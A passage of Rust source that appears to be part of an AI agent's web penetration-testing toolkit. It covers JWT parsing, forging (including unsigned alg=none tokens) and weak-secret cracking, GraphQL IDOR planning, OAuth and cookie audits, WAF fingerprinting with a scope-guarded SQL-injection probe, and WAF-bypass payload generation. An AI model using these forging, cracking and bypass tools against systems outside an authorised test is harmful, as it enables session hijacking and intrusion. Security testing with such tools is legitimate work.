//! Web 安全分析与 WAF 对抗工具（移植自 Decepticon Apache-2.0 的 web 工具集并扩展）：
//! JWT 解析/伪造/爆破、GraphQL 内省分析、OAuth 回调审计、Cookie 会话审计、
//! WAF 指纹识别（waf_detect）、WAF 绕过变体生成（waf_bypass_payload）、离线 payload 库检索。

use super::agent_tools_ext::{a_bool, a_limit};
use super::*;
use base64::Engine as _;
use hmac::{Hmac, Mac};
use once_cell::sync::Lazy;
use sha2::{Sha256, Sha384, Sha512};

const PAYLOAD_LIBRARY_JSON: &str = include_str!("../assets/payload_library.json");

static PAYLOAD_LIBRARY: Lazy<Vec<Value>> =
    Lazy::new(|| serde_json::from_str::<Vec<Value>>(PAYLOAD_LIBRARY_JSON).unwrap_or_default());

const DEFAULT_WEAK_SECRETS: &[&str] = &[
    "",
    "secret",
    "password",
    "admin",
    "changeme",
    "token",
    "jwt",
    "key",
    "your-256-bit-secret",
    "mysecret",
    "supersecret",
    "secretkey",
    "default",
    "test",
    "hello",
    "123456",
    "example",
];

pub(super) fn web_tool_specs() -> Vec<Value> {
    vec![
        tool(
            "jwt_parse",
            "Parse a JWT without verifying the signature and surface security findings (alg=none, kid traversal, jku/x5u, expired, no exp).",
            json!({"token": {"type": "string"}}),
            &["token"],
        ),
        tool(
            "jwt_forge",
            "Forge a JWT with arbitrary claims/header and alg (none/HS256/HS384/HS512).",
            json!({
                "claims_json": {"type": "string", "description": "JSON object for claims, e.g. {\"sub\":\"admin\",\"exp\":9999999999}"},
                "alg": {"type": "string", "description": "none | HS256 | HS384 | HS512"},
                "secret": {"type": "string"},
                "header_json": {"type": "string", "description": "Optional extra header JSON (kid/jku/x5u)"}
            }),
            &["claims_json"],
        ),
        tool(
            "jwt_crack",
            "Dictionary-attack an HS* JWT token against a wordlist (or the built-in weak-secret list).",
            json!({"token": {"type": "string"}, "wordlist": {"type": "string", "description": "newline-separated candidate secrets"}}),
            &["token"],
        ),
        tool(
            "graphql_plan",
            "Parse a GraphQL introspection JSON blob: list query/mutation counts, IDOR candidates (id/*Id args) and auto-generate baseline queries.",
            json!({"introspection_json": {"type": "string", "description": "Full JSON body returned by the introspection query"}}),
            &["introspection_json"],
        ),
        tool(
            "oauth_audit",
            "Audit an OAuth/OIDC callback URL for canonical issues (state/nonce, implicit flow, PKCE, redirect_uri, scope, code in fragment).",
            json!({
                "callback_url": {"type": "string"},
                "initial_request_url": {"type": "string", "description": "Optional authorize-endpoint URL for state/nonce comparison"},
                "public_client": {"type": "boolean"}
            }),
            &["callback_url"],
        ),
        tool(
            "cookie_audit",
            "Classify a cookie (framework fingerprint, JWT/base64/JSON decoding, Shannon entropy, flags) and flag weak signals.",
            json!({
                "name": {"type": "string"},
                "value": {"type": "string"},
                "secure": {"type": "boolean"},
                "http_only": {"type": "boolean"},
                "same_site": {"type": "string"}
            }),
            &["name", "value"],
        ),
        tool(
            "waf_detect",
            "Fingerprint a WAF/CDN from response headers/cookies/body, optionally sending safe probe requests (scope-guarded), and return vendor evidence + bypass next steps.",
            json!({
                "url": {"type": "string", "description": "Target URL; when set, sends a normal and a benign attack-signature probe"},
                "headers": {"type": "object", "description": "Offline mode: response headers"},
                "body": {"type": "string", "description": "Offline mode: response body"},
                "status": {"type": "integer", "description": "Offline mode: HTTP status code"},
                "probe": {"type": "boolean", "description": "Send probe requests when url is set (default true)"},
                "param": {"type": "string", "description": "Query parameter for the attack probe (default id)"},
                "timeout_s": {"type": "integer"}
            }),
            &[],
        ),
        tool(
            "waf_bypass_payload",
            "Generate WAF bypass variants for a payload (sqli/xss/command/traversal/ssrf/xxe/ssti/ldap/nosqli/generic) with encoding/comment/case mutations plus HTTP-layer hints.",
            json!({
                "payload": {"type": "string", "description": "Original payload; omit to use a baseline for vuln_class"},
                "vuln_class": {"type": "string", "description": "sqli|xss|command|traversal|ssrf|xxe|ssti|ldap|nosqli|generic"},
                "level": {"type": "string", "description": "light|medium|heavy (default medium)"},
                "max_variants": {"type": "integer"}
            }),
            &[],
        ),
        tool(
            "payload_library_search",
            "Search the bundled web/WAF payload library (127 entries: sqli/xss/ssrf/lfi/cmdi/ssti/ldap/nosqli/graphql/jwt/oauth/waf/...) by vuln_class and keyword.",
            json!({
                "vuln_class": {"type": "string"},
                "keyword": {"type": "string"},
                "limit": {"type": "integer"}
            }),
            &[],
        ),
    ]
}

// ==================== base64url / HMAC / 熵 ====================

fn b64url_encode(data: &[u8]) -> String {
    base64::engine::general_purpose::URL_SAFE_NO_PAD.encode(data)
}

fn b64url_decode(s: &str) -> Option<Vec<u8>> {
    let trimmed = s.trim();
    let no_pad = trimmed.trim_end_matches('=');
    base64::engine::general_purpose::URL_SAFE_NO_PAD
        .decode(no_pad)
        .ok()
        .or_else(|| {
            base64::engine::general_purpose::URL_SAFE
                .decode(trimmed)
                .ok()
        })
        .or_else(|| {
            base64::engine::general_purpose::STANDARD
                .decode(trimmed)
                .ok()
        })
}

fn sign_hs(alg: &str, key: &[u8], msg: &[u8]) -> Option<Vec<u8>> {
    match alg.to_ascii_uppercase().as_str() {
        "HS256" => {
            let mut mac = Hmac::<Sha256>::new_from_slice(key).ok()?;
            mac.update(msg);
            Some(mac.finalize().into_bytes().to_vec())
        }
        "HS384" => {
            let mut mac = Hmac::<Sha384>::new_from_slice(key).ok()?;
            mac.update(msg);
            Some(mac.finalize().into_bytes().to_vec())
        }
        "HS512" => {
            let mut mac = Hmac::<Sha512>::new_from_slice(key).ok()?;
            mac.update(msg);
            Some(mac.finalize().into_bytes().to_vec())
        }
        _ => None,
    }
}

fn verify_hs(alg: &str, key: &[u8], msg: &[u8], sig: &[u8]) -> bool {
    match alg.to_ascii_uppercase().as_str() {
        "HS256" => {
            let Ok(mut mac) = Hmac::<Sha256>::new_from_slice(key) else {
                return false;
            };
            mac.update(msg);
            mac.verify_slice(sig).is_ok()
        }
        "HS384" => {
            let Ok(mut mac) = Hmac::<Sha384>::new_from_slice(key) else {
                return false;
            };
            mac.update(msg);
            mac.verify_slice(sig).is_ok()
        }
        "HS512" => {
            let Ok(mut mac) = Hmac::<Sha512>::new_from_slice(key) else {
                return false;
            };
            mac.update(msg);
            mac.verify_slice(sig).is_ok()
        }
        _ => false,
    }
}

fn shannon_entropy(s: &str) -> f64 {
    if s.is_empty() {
        return 0.0;
    }
    let mut freq: std::collections::HashMap<char, usize> = std::collections::HashMap::new();
    for ch in s.chars() {
        *freq.entry(ch).or_insert(0) += 1;
    }
    let len = s.chars().count() as f64;
    let mut entropy = 0.0;
    for count in freq.values() {
        let p = *count as f64 / len;
        entropy -= p * p.log2();
    }
    entropy
}

fn now_unix() -> i64 {
    chrono::Utc::now().timestamp()
}

// ==================== JWT ====================

fn jwt_parts(token: &str) -> Vec<String> {
    token.trim().split('.').map(|s| s.to_string()).collect()
}

fn jwt_decode_segment(seg: &str) -> Option<Value> {
    let raw = b64url_decode(seg)?;
    let text = String::from_utf8_lossy(&raw);
    serde_json::from_str::<Value>(&text).ok()
}

impl AgentToolExecutor {
    fn tool_jwt_parse(&self, args: &Value) -> Result<String, String> {
        let token = a_str(args, "token");
        if token.trim().is_empty() {
            return Err("token 必填".into());
        }
        let mut findings: Vec<String> = Vec::new();
        let parts = jwt_parts(&token);
        let (h_seg, p_seg, s_seg) = if parts.len() == 3 {
            (parts[0].clone(), parts[1].clone(), parts[2].clone())
        } else {
            findings.push(format!(
                "malformed: expected 3 segments, got {}",
                parts.len()
            ));
            (
                parts.first().cloned().unwrap_or_default(),
                parts.get(1).cloned().unwrap_or_default(),
                parts.get(2).cloned().unwrap_or_default(),
            )
        };
        let header = jwt_decode_segment(&h_seg).unwrap_or_else(|| {
            findings.push("header not valid base64url JSON".into());
            json!({})
        });
        let claims = jwt_decode_segment(&p_seg).unwrap_or_else(|| {
            findings.push("body not valid base64url JSON".into());
            json!({})
        });
        let signature = b64url_decode(&s_seg);
        if signature.is_none() && !s_seg.is_empty() {
            findings.push("signature not valid base64url".into());
        }
        let alg = header
            .get("alg")
            .map(|v| match v {
                Value::String(s) => s.clone(),
                other => other.to_string(),
            })
            .unwrap_or_else(|| "none".into());
        let kid = header
            .get("kid")
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .to_string();
        let jku = header.get("jku").and_then(|v| v.as_str()).unwrap_or("");
        let x5u = header.get("x5u").and_then(|v| v.as_str()).unwrap_or("");
        if alg.eq_ignore_ascii_case("none") {
            findings.push("alg=none — server MAY accept unsigned tokens (CVE class)".into());
        }
        if alg.eq_ignore_ascii_case("hs256") && !jku.is_empty() {
            findings.push("alg=HS256 with jku header — key confusion candidate".into());
        }
        if !kid.is_empty() && (kid.contains("../") || kid.to_ascii_lowercase().contains("%2f")) {
            findings.push("kid contains path traversal — file read / SQLi candidate".into());
        }
        if !jku.is_empty() {
            findings.push("jku points at an attacker-influenced host — key confusion".into());
        }
        if !x5u.is_empty() {
            findings.push("x5u points at an attacker-influenced host — key confusion".into());
        }
        let exp = claims.get("exp").and_then(|v| v.as_i64());
        let expired = exp.map(|e| e < now_unix()).unwrap_or(false);
        if expired {
            findings.push("token already expired — test whether server enforces exp".into());
        }
        if exp.is_none() {
            findings.push("no exp claim — server MAY accept forever-valid tokens".into());
        }
        Ok(json!({
            "header": header,
            "claims": claims,
            "findings": findings,
            "expired": expired,
            "segments": { "header": h_seg, "payload": p_seg, "signatureLen": s_seg.len() },
            "signatureBytes": signature.map(|v| v.len()).unwrap_or(0)
        })
        .to_string())
    }

    fn tool_jwt_forge(&self, args: &Value) -> Result<String, String> {
        let claims_raw = a_str(args, "claims_json");
        let claims: Value = if claims_raw.trim().is_empty() {
            json!({})
        } else {
            serde_json::from_str(&claims_raw)
                .map_err(|e| format!("claims_json 不是合法 JSON: {e}"))?
        };
        let mut alg = a_str(args, "alg");
        if alg.trim().is_empty() {
            alg = "none".into();
        }
        let alg = alg.to_ascii_uppercase();
        if alg != "NONE" && !matches!(alg.as_str(), "HS256" | "HS384" | "HS512") {
            return Err(format!(
                "unsupported alg: {alg} — use none/HS256/HS384/HS512"
            ));
        }
        let header_raw = a_str(args, "header_json");
        let mut header: Value = if header_raw.trim().is_empty() {
            json!({})
        } else {
            serde_json::from_str(&header_raw)
                .map_err(|e| format!("header_json 不是合法 JSON: {e}"))?
        };
        if let Some(obj) = header.as_object_mut() {
            obj.insert(
                "alg".into(),
                json!(if alg == "NONE" {
                    "none".to_string()
                } else {
                    alg.clone()
                }),
            );
            obj.entry("typ".to_string()).or_insert_with(|| json!("JWT"));
        }
        let header_seg = b64url_encode(
            serde_json::to_string(&header)
                .map_err(|e| e.to_string())?
                .as_bytes(),
        );
        let payload_seg = b64url_encode(
            serde_json::to_string(&claims)
                .map_err(|e| e.to_string())?
                .as_bytes(),
        );
        let signing_input = format!("{header_seg}.{payload_seg}");
        let signature = if alg == "NONE" {
            Vec::new()
        } else {
            let secret = a_str(args, "secret");
            if secret.is_empty() {
                return Err("secret required for HMAC alg".into());
            }
            sign_hs(&alg, secret.as_bytes(), signing_input.as_bytes())
                .ok_or_else(|| format!("unsupported HMAC alg: {alg}"))?
        };
        let token = format!("{signing_input}.{}", b64url_encode(&signature));
        Ok(json!({
            "token": token,
            "alg": if alg == "NONE" { "none".to_string() } else { alg },
            "header": header,
            "claims": claims
        })
        .to_string())
    }

    fn tool_jwt_crack(&self, args: &Value) -> Result<String, String> {
        let token = a_str(args, "token");
        if token.trim().is_empty() {
            return Err("token 必填".into());
        }
        let parts = jwt_parts(&token);
        if parts.len() != 3 {
            return Err("token 必须是 3 段 JWT".into());
        }
        let header = jwt_decode_segment(&parts[0]).ok_or("header 不是合法 base64url JSON")?;
        let alg = header
            .get("alg")
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .to_string();
        if !matches!(
            alg.to_ascii_uppercase().as_str(),
            "HS256" | "HS384" | "HS512"
        ) {
            return Ok(json!({
                "cracked": false,
                "secret": null,
                "tried": 0,
                "alg": alg,
                "note": "仅支持 HS256/HS384/HS512 字典爆破"
            })
            .to_string());
        }
        let sig = b64url_decode(&parts[2]).unwrap_or_default();
        let signing_input = format!("{}.{}", parts[0], parts[1]);
        let wordlist = a_str(args, "wordlist");
        let candidates: Vec<String> = if wordlist.trim().is_empty() {
            DEFAULT_WEAK_SECRETS.iter().map(|s| s.to_string()).collect()
        } else {
            wordlist.lines().map(|s| s.to_string()).collect()
        };
        let mut found: Option<String> = None;
        let mut tried = 0i64;
        for cand in &candidates {
            tried += 1;
            if verify_hs(&alg, cand.as_bytes(), signing_input.as_bytes(), &sig) {
                found = Some(cand.clone());
                break;
            }
        }
        Ok(json!({
            "cracked": found.is_some(),
            "secret": found,
            "tried": tried,
            "alg": alg.to_ascii_uppercase()
        })
        .to_string())
    }

    // ==================== GraphQL ====================

    fn tool_graphql_plan(&self, args: &Value) -> Result<String, String> {
        let raw = a_str(args, "introspection_json");
        let data: Value = if raw.trim().is_empty() {
            args.get("introspection")
                .cloned()
                .ok_or("introspection_json 必填")?
        } else {
            serde_json::from_str(&raw)
                .map_err(|e| format!("introspection_json 不是合法 JSON: {e}"))?
        };
        let root = if data.get("data").is_some() {
            data.get("data").cloned().unwrap_or(json!({}))
        } else {
            data.clone()
        };
        let schema = root
            .get("__schema")
            .or_else(|| root.get("schema"))
            .cloned()
            .unwrap_or(Value::Null);
        if schema.is_null() {
            return Ok(json!({
                "query_type": null,
                "mutation_type": null,
                "query_count": 0,
                "mutation_count": 0,
                "idor_candidates": [],
                "note": "introspection response missing __schema — introspection may be disabled"
            })
            .to_string());
        }
        let query_type = schema
            .pointer("/queryType/name")
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .to_string();
        let mutation_type = schema
            .pointer("/mutationType/name")
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .to_string();
        let subscription_type = schema
            .pointer("/subscriptionType/name")
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .to_string();
        let mut types: std::collections::HashMap<String, Value> = std::collections::HashMap::new();
        if let Some(arr) = schema.get("types").and_then(|v| v.as_array()) {
            for t in arr {
                if let Some(name) = t.get("name").and_then(|v| v.as_str()) {
                    types.insert(name.to_string(), t.clone());
                }
            }
        }

        let fields_of = |type_name: &str| -> Vec<Value> {
            let Some(t) = types.get(type_name) else {
                return vec![];
            };
            let mut out = Vec::new();
            if let Some(fields) = t.get("fields").and_then(|v| v.as_array()) {
                for f in fields {
                    let fname = f.get("name").and_then(|v| v.as_str()).unwrap_or("");
                    let mut args_list = Vec::new();
                    if let Some(aarr) = f.get("args").and_then(|v| v.as_array()) {
                        for a in aarr {
                            let aname = a.get("name").and_then(|v| v.as_str()).unwrap_or("");
                            let (atype, alist, ann) = unwrap_gql_type(a.get("type"));
                            args_list.push(json!({
                                "name": aname,
                                "type": atype,
                                "is_list": alist,
                                "non_null": ann,
                                "default": a.get("defaultValue").cloned().unwrap_or(Value::Null)
                            }));
                        }
                    }
                    let (ret, is_list, _) = unwrap_gql_type(f.get("type"));
                    out.push(json!({
                        "name": fname,
                        "args": args_list,
                        "return_type": ret,
                        "is_list": is_list,
                        "deprecated": f.get("isDeprecated").and_then(|v| v.as_bool()).unwrap_or(false)
                    }));
                }
            }
            out
        };

        let query_fields = fields_of(&query_type);
        let mutation_fields = fields_of(&mutation_type);
        let is_id_arg = |name: &str| {
            name == "id" || name.ends_with("_id") || name.ends_with("Id") || name.ends_with("ID")
        };
        let mut idor_candidates = Vec::new();
        for (kind, label, fields) in [
            ("query", "Query", &query_fields),
            ("mutation", "Mutation", &mutation_fields),
        ] {
            for f in fields {
                let fname = f.get("name").and_then(|v| v.as_str()).unwrap_or("");
                let arg_names: Vec<String> = f
                    .get("args")
                    .and_then(|v| v.as_array())
                    .map(|a| {
                        a.iter()
                            .filter_map(|x| {
                                x.get("name")
                                    .and_then(|n| n.as_str())
                                    .map(|s| s.to_string())
                            })
                            .collect()
                    })
                    .unwrap_or_default();
                if arg_names.iter().any(|n| is_id_arg(n)) {
                    let sample =
                        generate_gql_query(fname, kind, &types, &query_fields, &mutation_fields);
                    idor_candidates.push(json!({
                        "kind": label,
                        "field": fname,
                        "args": arg_names,
                        "sample_query": sample
                    }));
                }
            }
        }
        let mut query_names = Vec::new();
        for f in &query_fields {
            if let Some(n) = f.get("name").and_then(|v| v.as_str()) {
                query_names.push(n.to_string());
            }
        }
        let mut mutation_names = Vec::new();
        for f in &mutation_fields {
            if let Some(n) = f.get("name").and_then(|v| v.as_str()) {
                mutation_names.push(n.to_string());
            }
        }
        Ok(json!({
            "query_type": if query_type.is_empty() { Value::Null } else { json!(query_type) },
            "mutation_type": if mutation_type.is_empty() { Value::Null } else { json!(mutation_type) },
            "subscription_type": if subscription_type.is_empty() { Value::Null } else { json!(subscription_type) },
            "query_count": query_fields.len(),
            "mutation_count": mutation_fields.len(),
            "query_fields": query_names,
            "mutation_fields": mutation_names,
            "types_count": types.len(),
            "idor_candidates": idor_candidates
        })
        .to_string())
    }

    // ==================== OAuth ====================

    fn tool_oauth_audit(&self, args: &Value) -> Result<String, String> {
        let callback_url = a_str(args, "callback_url");
        if callback_url.trim().is_empty() {
            return Err("callback_url 必填".into());
        }
        let initial = a_str(args, "initial_request_url");
        let public_client = a_bool(args, "public_client");
        let params = parse_url_params(&callback_url);
        let initial_params = if initial.trim().is_empty() {
            std::collections::BTreeMap::new()
        } else {
            parse_url_params(&initial)
        };
        let single = |m: &std::collections::BTreeMap<String, Vec<String>>, k: &str| -> String {
            m.get(k)
                .and_then(|v| v.first())
                .cloned()
                .unwrap_or_default()
        };
        let mut findings: Vec<Value> = Vec::new();
        let mut push = |id: &str, sev: &str, title: &str, detail: String, rec: &str| {
            findings.push(json!({
                "id": id,
                "severity": sev,
                "title": title,
                "detail": detail,
                "recommendation": rec
            }));
        };
        let response_type = {
            let r = single(&initial_params, "response_type");
            if r.is_empty() {
                single(&params, "response_type")
            } else {
                r
            }
        };
        if response_type == "token" {
            push(
                "oauth.implicit-flow",
                "high",
                "Implicit flow in use",
                "response_type=token delivers the access token in the URL fragment, exposing it to history and referrers. Deprecated by RFC 9700.".into(),
                "Use authorization code + PKCE instead.",
            );
        }
        let state = single(&params, "state");
        if state.is_empty() {
            push(
                "oauth.state-missing",
                "high",
                "Callback has no state parameter",
                "CSRF protection requires state. RFC 6749 §10.12.".into(),
                "Always generate and validate a per-session state value.",
            );
        } else {
            let entropy = shannon_entropy(&state);
            if state.chars().count() < 32 {
                push(
                    "oauth.state-short",
                    "medium",
                    "state parameter is too short",
                    format!(
                        "state={state:?} ({} chars). Below the RFC 6819 recommended 128-bit equivalent.",
                        state.chars().count()
                    ),
                    "",
                );
            }
            if entropy < 2.5 {
                push(
                    "oauth.state-low-entropy",
                    "medium",
                    "state parameter has low Shannon entropy",
                    format!("entropy={entropy:.2} bits/char — may be predictable."),
                    "",
                );
            }
            let initial_state = single(&initial_params, "state");
            if !initial_state.is_empty() && initial_state != state {
                push(
                    "oauth.state-mismatch",
                    "critical",
                    "state returned by AS does not match initial value",
                    format!(
                        "initial={initial_state:?} callback={state:?}. Authorisation server is not echoing the client's state."
                    ),
                    "",
                );
            }
        }
        let scope = {
            let s = single(&initial_params, "scope");
            if s.is_empty() {
                single(&params, "scope")
            } else {
                s
            }
        };
        if scope.split_whitespace().any(|s| s == "openid") {
            let nonce = single(&initial_params, "nonce");
            if nonce.is_empty() {
                push(
                    "oidc.nonce-missing",
                    "high",
                    "OIDC flow without nonce",
                    "nonce is required for OIDC implicit / hybrid flows (OIDC Core §3.1.2).".into(),
                    "Generate a per-request nonce and verify it in the ID token.",
                );
            }
        }
        let code = single(&params, "code");
        let fragment = callback_url.split('#').nth(1).unwrap_or("");
        if !code.is_empty() && fragment.contains("code=") {
            push(
                "oauth.code-in-fragment",
                "high",
                "Authorization code delivered in URL fragment",
                "Fragments are leaked via document.location and browser history.".into(),
                "Use response_mode=query or form_post.",
            );
        }
        if public_client {
            let challenge = single(&initial_params, "code_challenge");
            if challenge.is_empty() {
                push(
                    "oauth.pkce-missing",
                    "high",
                    "Public client without PKCE",
                    "RFC 9700 requires PKCE for all OAuth clients, especially public ones.".into(),
                    "Send code_challenge + code_challenge_method=S256.",
                );
            } else {
                let method = single(&initial_params, "code_challenge_method");
                if method.is_empty() || method.eq_ignore_ascii_case("plain") {
                    push(
                        "oauth.pkce-plain",
                        "medium",
                        "PKCE using plain method",
                        "code_challenge_method=plain is weaker than S256 and forbidden for public clients.".into(),
                        "",
                    );
                }
            }
        }
        let redirect_uri = single(&initial_params, "redirect_uri");
        if !redirect_uri.is_empty() {
            let lower = redirect_uri.to_ascii_lowercase();
            if lower.contains("%252e%252e")
                || lower.contains("%2e%2e")
                || redirect_uri.contains("../")
                || lower.contains("..%2f")
            {
                push(
                    "oauth.redirect-uri-traversal",
                    "high",
                    "redirect_uri contains path traversal",
                    format!("redirect_uri={redirect_uri:?}"),
                    "Validate redirect_uri against an exact-match allowlist.",
                );
            }
            if redirect_uri.contains('@') {
                push(
                    "oauth.redirect-uri-userinfo",
                    "medium",
                    "redirect_uri contains userinfo component",
                    format!("redirect_uri={redirect_uri:?} — URL parser confusion candidate."),
                    "",
                );
            }
        }
        if !scope.is_empty()
            && scope
                .split_whitespace()
                .any(|s| matches!(s, "*" | "all" | "admin"))
        {
            push(
                "oauth.scope-wildcard",
                "medium",
                "Scope contains wildcard / admin token",
                format!("scope={scope:?} — least-privilege violation."),
                "",
            );
        }
        Ok(json!({
            "callback_url": callback_url,
            "params": params.keys().cloned().collect::<Vec<_>>(),
            "count": findings.len(),
            "findings": findings
        })
        .to_string())
    }

    // ==================== Cookie ====================

    fn tool_cookie_audit(&self, args: &Value) -> Result<String, String> {
        let name = a_str(args, "name");
        let value = a_str(args, "value");
        if name.is_empty() {
            return Err("name 必填".into());
        }
        let secure = a_bool(args, "secure");
        let http_only = a_bool(args, "http_only");
        let same_site = a_str(args, "same_site");
        let framework = cookie_framework(&name);
        let mut findings: Vec<String> = Vec::new();
        let entropy = shannon_entropy(&value);
        let classes = classify_cookie_chars(&value);
        let mut format = "opaque".to_string();
        let mut decoded: Value = Value::Null;
        if let Some(jwt) = try_cookie_jwt(&value) {
            format = "jwt".into();
            decoded = jwt;
            findings.push("cookie is a JWT — run jwt_parse for deep analysis".into());
        } else if let Some(b64json) = try_cookie_b64_json(&value) {
            format = "base64-json".into();
            decoded = b64json;
            findings.push("cookie is base64-encoded JSON — signed-cookie candidate".into());
        } else if is_b64_like(&value) && value.len() >= 16 {
            format = "base64-opaque".into();
        }
        if entropy < 3.0 && format == "opaque" {
            findings.push(format!(
                "low Shannon entropy ({entropy:.2}) — predictable session ID candidate"
            ));
        }
        if value.chars().count() < 12 {
            findings.push(format!(
                "cookie value too short ({} chars)",
                value.chars().count()
            ));
        }
        if !secure {
            findings.push("Secure flag not set — cookie can be sent over plain HTTP".into());
        }
        if !http_only && framework.is_some() {
            findings.push("HttpOnly not set on a session cookie — XSS can steal it".into());
        }
        if same_site.is_empty() || same_site.eq_ignore_ascii_case("none") {
            findings.push(
                "SameSite not set or None — cookie MAY be sent on cross-site requests (CSRF risk)"
                    .into(),
            );
        }
        let value_preview: String = if value.chars().count() > 120 {
            let p: String = value.chars().take(120).collect();
            format!("{p}...")
        } else {
            value.clone()
        };
        Ok(json!({
            "name": name,
            "value": value_preview,
            "framework": framework,
            "format": format,
            "decoded": decoded,
            "shannon_entropy": (entropy * 1000.0).round() / 1000.0,
            "char_classes": classes,
            "findings": findings
        })
        .to_string())
    }

    // ==================== WAF 指纹识别 ====================

    async fn tool_waf_detect(&self, args: &Value) -> Result<String, String> {
        let url = a_str(args, "url");
        let probe = args
            .get("probe")
            .and_then(|v| v.as_bool())
            .unwrap_or(!url.is_empty());
        let timeout_s = {
            let t = a_i64(args, "timeout_s");
            if t <= 0 { 8 } else { t.clamp(1, 30) as u64 }
        };
        let mut offline_headers: std::collections::BTreeMap<String, String> =
            std::collections::BTreeMap::new();
        if let Some(obj) = args.get("headers").and_then(|v| v.as_object()) {
            for (k, v) in obj {
                offline_headers.insert(k.to_ascii_lowercase(), value_to_header(v));
            }
        }
        let offline_body = a_str(args, "body");
        let offline_status = a_i64(args, "status");
        let mut vendors: std::collections::BTreeMap<String, (i64, Vec<String>)> =
            std::collections::BTreeMap::new();
        let mut blocked = false;
        let mut probes_out: Vec<Value> = Vec::new();

        if !url.is_empty() && probe {
            scope_guard(&self.state, self.task_id, &url).map_err(|e| e.msg)?;
            let client = reqwest::Client::builder()
                .timeout(std::time::Duration::from_secs(timeout_s))
                .redirect(reqwest::redirect::Policy::none())
                .build()
                .map_err(|e| e.to_string())?;
            let param = {
                let p = a_str(args, "param");
                if p.is_empty() { "id".into() } else { p }
            };
            let sep = if url.contains('?') { '&' } else { '?' };
            let probe_url = format!("{url}{sep}{param}=1%27%20OR%20%271%27%3D%271--");
            for (label, u) in [("normal", url.clone()), ("attack", probe_url)] {
                // 按 host 共享限速池（多 worker 并发同目标自动限速）
                ruoyi_harness::host_wait_url(&u).await;
                let started = Instant::now();
                match client.get(&u).send().await {
                    Ok(resp) => {
                        let status = resp.status().as_u16() as i64;
                        let mut headers: std::collections::BTreeMap<String, String> =
                            std::collections::BTreeMap::new();
                        let mut cookies: Vec<String> = Vec::new();
                        for (k, v) in resp.headers() {
                            let key = k.as_str().to_ascii_lowercase();
                            let val = v.to_str().unwrap_or("").to_string();
                            if key == "set-cookie" {
                                cookies.push(val.clone());
                            }
                            headers.entry(key).or_insert(val);
                        }
                        let body = resp.text().await.unwrap_or_default();
                        let snippet: String = body.chars().take(600).collect();
                        let analysis =
                            analyze_waf_fingerprint(status, &headers, &cookies.join("; "), &body);
                        if analysis.blocked {
                            blocked = true;
                        }
                        for (vendor, score, evidence) in &analysis.vendors {
                            let e = vendors.entry(vendor.clone()).or_insert((0, Vec::new()));
                            e.0 += score;
                            for ev in evidence {
                                if !e.1.contains(ev) {
                                    e.1.push(ev.clone());
                                }
                            }
                        }
                        probes_out.push(json!({
                            "label": label,
                            "url": u,
                            "statusCode": status,
                            "elapsedMs": started.elapsed().as_millis() as i64,
                            "headers": headers,
                            "setCookies": cookies,
                            "bodyLen": body.len(),
                            "bodySnippet": snippet,
                            "blocked": analysis.blocked,
                            "vendors": analysis.vendors.iter().map(|(v, s, e)| json!({"vendor": v, "score": s, "evidence": e})).collect::<Vec<_>>()
                        }));
                    }
                    Err(e) => {
                        probes_out.push(json!({
                            "label": label,
                            "url": u,
                            "error": e.to_string()
                        }));
                    }
                }
            }
        } else if !offline_headers.is_empty() || !offline_body.is_empty() || offline_status > 0 {
            let analysis =
                analyze_waf_fingerprint(offline_status, &offline_headers, "", &offline_body);
            blocked = analysis.blocked;
            for (vendor, score, evidence) in analysis.vendors {
                vendors.insert(vendor, (score, evidence));
            }
        }

        let vendor_list: Vec<Value> = vendors
            .iter()
            .map(|(vendor, (score, evidence))| {
                json!({
                    "vendor": vendor,
                    "score": score,
                    "evidence": evidence,
                    "recommendations": waf_recommendations(vendor)
                })
            })
            .collect();
        let mut next_steps: Vec<String> = Vec::new();
        if vendor_list.is_empty() && !blocked {
            next_steps.push("未识别到 WAF 指纹：先确认 403/429 是应用鉴权/限流还是拦截页".into());
            next_steps.push("提供 url 做探测，或对比无害请求与攻击特征请求的响应差异".into());
        } else if vendor_list.is_empty() && blocked {
            next_steps
                .push("检测到拦截行为但未命中已知指纹：记录状态码/拦截页/响应头作为证据".into());
            next_steps
                .push("降低速率，尝试 payload 混淆与 HTTP 层绕过（waf_bypass_payload）".into());
        } else {
            next_steps.push("调用 waf_bypass_payload 生成混淆变体并逐条验证".into());
            next_steps.push("检查源站 IP 暴露面（证书透明/未接入子域/被动 DNS）".into());
            next_steps.push("按 waf-bypass 技能执行并记录每次尝试与结果".into());
        }
        if blocked {
            next_steps.push("禁止把被 WAF 拦截误判为无漏洞；记录拦截证据并写明边界".into());
        }
        let out = json!({
            "url": if url.is_empty() { Value::Null } else { json!(url) },
            "probe": probe && !url.is_empty(),
            "blocked": blocked,
            "vendors": vendor_list,
            "probes": probes_out,
            "next_steps": next_steps
        });
        Ok(wrap_untrusted("waf_detect", &out.to_string()))
    }

    // ==================== WAF 绕过变体生成 ====================

    fn tool_waf_bypass_payload(&self, args: &Value) -> Result<String, String> {
        let vuln_class = {
            let c = a_str(args, "vuln_class").to_ascii_lowercase();
            if c.is_empty() { "generic".into() } else { c }
        };
        let level = {
            let l = a_str(args, "level").to_ascii_lowercase();
            if l.is_empty() { "medium".into() } else { l }
        };
        let mut payload = a_str(args, "payload");
        if payload.trim().is_empty() {
            payload = baseline_payload(&vuln_class).to_string();
        }
        if payload.is_empty() {
            return Err("payload 必填（或提供受支持的 vuln_class 使用基线）".into());
        }
        let max_variants = a_limit(args, 24, 60) as usize;
        let mut variants = generate_bypass_variants(&payload, &vuln_class, &level);
        variants.truncate(max_variants);
        let hints = http_layer_hints(&vuln_class, &level);
        Ok(json!({
            "vuln_class": vuln_class,
            "level": level,
            "original": payload,
            "count": variants.len(),
            "variants": variants,
            "http_layer_hints": hints,
            "next_steps": [
                "逐条发送变体并对比响应（状态码/长度/时间/回显），记录每条结果",
                "优先尝试 medium 档；被拦再升级 heavy 或换 HTTP 层绕过",
                "HTTP 层绕过（chunked/Content-Type/charset/HPP）需确认目标解析行为",
                "成功绕过需保存最小证据（请求/响应/影响），并遵守授权与速率限制"
            ]
        })
        .to_string())
    }

    // ==================== Payload 库检索 ====================

    fn tool_payload_library_search(&self, args: &Value) -> Result<String, String> {
        let vuln_class = a_str(args, "vuln_class").to_ascii_lowercase();
        let keyword = a_str(args, "keyword").to_ascii_lowercase();
        let limit = a_limit(args, 20, 100) as usize;
        let mut results: Vec<Value> = Vec::new();
        let mut total = 0usize;
